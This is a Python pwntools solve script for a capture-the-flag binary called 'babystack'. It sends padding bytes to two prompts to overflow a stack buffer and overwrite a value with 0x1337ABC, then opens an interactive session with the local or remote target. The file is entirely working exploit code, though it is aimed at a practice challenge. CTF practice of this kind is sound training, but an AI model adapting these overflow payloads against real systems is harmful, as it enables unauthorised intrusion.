from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./babystack"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]), ssl=True)
    return exe.process()

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    sa(b'flag1:', b'a' * 0x18)
    sa(b'flag2:', b'a' * 248 + p(0x1337ABC))
    check()

if __name__ == "__main__":
    main()
